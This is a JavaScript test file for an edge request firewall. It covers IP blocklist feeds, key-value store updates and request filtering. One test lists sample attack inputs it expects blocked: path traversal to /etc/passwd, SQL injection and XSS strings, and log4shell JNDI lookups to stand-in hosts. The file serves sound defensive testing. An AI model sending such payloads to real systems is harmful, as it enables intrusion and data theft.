import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { test } from 'node:test';
import { buildEdge } from '../../scripts/lib/build-edge.mjs';
import { buildKeys, cidrRange, diff, fetchFeeds, ip4, parseDrop, parseTor, toRanges, writeStore } from './feeds.mjs';

// The edge code itself (infra/cloudfront/shield.js), run against a KeyValueStore made of `keys`.
function edge(keys = new Map()) {
  const code = readFileSync(new URL('../../infra/cloudfront/shield.js', import.meta.url), 'utf8');
  const kvs = { get: async (key) => { if (!keys.has(key)) throw new Error('not found'); return keys.get(key); } };
  return new Function('kvs', `${code}; return { shield, shieldListed };`)(kvs);
}
const request = (uri, headers = {}) => ({
  uri, headers: Object.fromEntries(Object.entries({ 'user-agent': 'Mozilla/5.0 (Macintosh) Chrome/131', ...headers }).map(([k, v]) => [k, { value: v }])),
});
const ipOf = (n) => [24, 16, 8, 0].map((s) => Math.floor(n / 2 ** s) % 256).join('.');

test('CIDRs become merged ranges; nothing wider than a /8', () => {
  assert.deepEqual(cidrRange('10.0.0.0/8'), [167772160, 184549375]);
  assert.deepEqual(cidrRange('1.2.3.4'), [ip4('1.2.3.4'), ip4('1.2.3.4')]);
  assert.equal(cidrRange('0.0.0.0/0'), null);
  assert.equal(cidrRange('1.2.3/24'), null);
  assert.deepEqual(toRanges(['1.2.3.0/25', '1.2.3.128/25', '1.2.3.4']), [[ip4('1.2.3.0'), ip4('1.2.3.255')]]);
});

test('feeds parse; a short download is refused so the store keeps its list', async () => {
  assert.deepEqual(parseDrop('{"cidr":"1.10.16.0/20","sblid":"x"}\n{"type":"metadata","timestamp":1}\n'), ['1.10.16.0/20']);
  assert.deepEqual(parseTor('1.2.3.4\nnot-an-ip\n5.6.7.8\n'), ['1.2.3.4', '5.6.7.8']);
  const fake = async () => ({ ok: true, text: async () => '{"cidr":"1.2.3.0/24"}\n' });
  await assert.rejects(fetchFeeds(['drop'], fake), /only 1 entries/);
});

test('listed addresses are found at the edge and others are not, through every key shape', async () => {
  const entries = [
    '20.0.0.0/14', // whole /16s ("*")
    '30.1.16.0/20', '30.1.200.7', // ranges in a /16
    '40.2.9.0/24', // a whole /24 inside a crowded /16
  ];
  for (let i = 0; i < 300; i++) entries.push(`40.2.${i % 256}.${(i * 7) % 256}`); // too many for one value: "+"
  const keys = buildKeys(toRanges(entries));
  assert.equal(keys.get('s#20.1'), '*');
  assert.equal(keys.get('s#40.2'), '+');
  assert.equal(keys.get('s#40.2.9'), '*');
  for (const value of keys.values()) assert.ok(value.length <= 1000);
  const { shieldListed } = edge(keys);
  const ranges = toRanges(entries);
  const listed = (n) => ranges.some(([lo, hi]) => n >= lo && n <= hi);
  const probes = [ip4('20.3.255.255'), ip4('20.4.0.0'), ip4('30.1.16.0'), ip4('30.1.31.255'), ip4('30.1.32.0'), ip4('30.1.200.7'), ip4('30.1.200.8'), ip4('40.2.9.77'), ip4('9.9.9.9')];
  for (let i = 0; i < 2000; i++) probes.push(ip4('40.2.0.0') + Math.floor(Math.random() * 65536));
  for (const n of probes) assert.equal(await shieldListed(ipOf(n)), listed(n), ipOf(n));
  assert.equal(await shieldListed('2001:db8::1'), false);
});

test('the real feeds fit the store', { skip: !process.env.SHIELD_FEED_DIR && 'set SHIELD_FEED_DIR to a folder with drop.json and tor.txt' }, () => {
  const dir = process.env.SHIELD_FEED_DIR;
  const drop = buildKeys(toRanges(parseDrop(readFileSync(`${dir}/drop.json`, 'utf8'))));
  const both = buildKeys(toRanges([...parseDrop(readFileSync(`${dir}/drop.json`, 'utf8')), ...parseTor(readFileSync(`${dir}/tor.txt`, 'utf8'))]));
  const bytes = (keys) => [...keys].reduce((n, [k, v]) => n + k.length + v.length, 0);
  console.log(`drop: ${drop.size} keys, ${bytes(drop)} bytes; drop+tor: ${both.size} keys, ${bytes(both)} bytes`);
  assert.ok(bytes(both) < 4_000_000); // the store holds 5 MB, shared with the sites' rules
  for (const value of both.values()) assert.ok(value.length <= 1000);
});

test('only Shield keys are changed, in batches of 50 with the ETag passed along', async () => {
  const current = new Map([['s#1.2', '*'], ['s#3.4', 'a-b'], ['example.com', '{}'], ['example.com#r', '[]']]);
  const wanted = new Map([['s#1.2', '*'], ['s#3.4', 'a-c'], ...Array.from({ length: 60 }, (_, i) => [`s#9.${i}`, '*'])]);
  const changes = diff(current, wanted);
  assert.equal(changes.puts.length, 61);
  assert.deepEqual(changes.deletes, []);
  assert.deepEqual(diff(new Map([['s#7.7', '*'], ['site.com', '{}']]), new Map()).deletes, [{ Key: 's#7.7' }]);
  const calls = [];
  class DescribeKeyValueStoreCommand { constructor(input) { this.input = input; } }
  class UpdateKeysCommand { constructor(input) { this.input = input; } }
  let etag = 0;
  const client = { send: async (cmd) => { calls.push(cmd); return { ETag: `e${etag++}` }; } };
  await writeStore(client, 'arn', changes, { DescribeKeyValueStoreCommand, UpdateKeysCommand });
  const updates = calls.filter((c) => c instanceof UpdateKeysCommand);
  assert.deepEqual(updates.map((c) => c.input.Puts.length), [50, 11]);
  assert.deepEqual(updates.map((c) => c.input.IfMatch), ['e0', 'e1']);
});

test('attacks are refused', async () => {
  const { shield } = edge();
  const cases = [
    ['/../../etc/passwd', '', 'path traversal'],
    ['/static/%2e%2e%2f%2e%2e%2fwin.ini', '', 'path traversal'],
    ['/.env', '', 'sensitive file'],
    ['/app/.git/config', '', 'sensitive file'],
    ['/wp-config.php', '', 'sensitive file'],
    ['/search', '?q=1%27%20UNION%20SELECT%20password%20FROM%20users--', 'sql injection'],
    ['/item', "?id=1' or '1'='1", 'sql injection'],
    ['/item', '?id=1;SELECT%20pg_sleep(5)', 'sql injection'],
    ['/p', '?name=%3Cscript%3Ealert(1)%3C/script%3E', 'cross-site scripting'],
    ['/p', '?next=javascript:alert(document.cookie)', 'cross-site scripting'],
    ['/p', '?x=%253Csvg%2520onload%253Dalert(1)%253E', 'cross-site scripting'], // double-encoded
    ['/', '?x=${jndi:ldap://evil.example/a}', 'log4shell'],
    ['/cgi-bin/x', '?c=/bin/sh', 'system file'],
  ];
  for (const [uri, qs, reason] of cases) assert.equal(await shield(request(uri), '9.9.9.9', qs), reason, uri + qs);
  assert.equal(await shield(request('/', { referer: '${jndi:dns://x.example/a}' }), '9.9.9.9', ''), 'log4shell');
  assert.equal(await shield(request('/', { 'user-agent': 'sqlmap/1.8' }), '9.9.9.9', ''), 'scanner');
  assert.equal(await shield(request('/', { 'user-agent': 'Mozilla/5.0 Nuclei' }), '9.9.9.9', ''), 'scanner');
});

test('ordinary traffic passes', async () => {
  const { shield } = edge(new Map([['s#9.9', '*']]));
  const fine = [
    ['/', ''], ['/pricing/', ''], ['/dash/', '?tab=domains'], ['/callback.html', '?code=4f9c2e7a-1b2c&state=xyz'],
    ['/search', '?q=rock+and+roll'], ['/search', "?q=what's+the+best+select+plan"], ['/search', '?q=Tom%27s+and+Jerry%27s+union+station'],
    ['/blog/how-to-select-a-domain-from-our-list', ''], ['/docs/', '?ref=newsletter&utm_source=email&utm_medium=link'],
    ['/assets/app.9f3c1e.js', ''], ['/img/logo.svg', ''], ['/contact/', '?email=a%2Bb%40example.com'],
    ['/products/orange-juice-1l', '?or=1'], ['/api/thing', '?filter=price%3E10%20and%20size%3D2'],
    ['/legal/', '?section=cookies'], ['/en/onboarding', ''], ['/event-loading/', '?on=1'],
  ];
  for (const [uri, qs] of fine) assert.equal(await shield(request(uri), '1.1.1.1', qs), null, uri + qs);
  assert.equal(await shield(request('/'), '9.9.0.1', ''), 'listed IP');
  assert.equal(await shield(request('/', { 'user-agent': 'curl/8.5' }), '1.1.1.1', ''), null); // curl is the per-site bots rule
});

test('the edge functions build with Shield and stay under 10 KB', () => {
  for (const [file, opts] of [['infra/cloudfront/url-rewrite.js', {}], ['infra/cloudfront/site-edge.js', { router: true }], ['infra/cloudfront/site-edge.js', { router: false }]]) {
    const code = buildEdge(file, opts);
    assert.ok(code.includes('async function shield('), file);
    assert.ok(!code.includes('__SHIELD__') && !code.includes('__ROUTER__'), file);
    assert.ok(Buffer.byteLength(code) <= 10240, `${file}: ${Buffer.byteLength(code)} bytes`);
  }
});
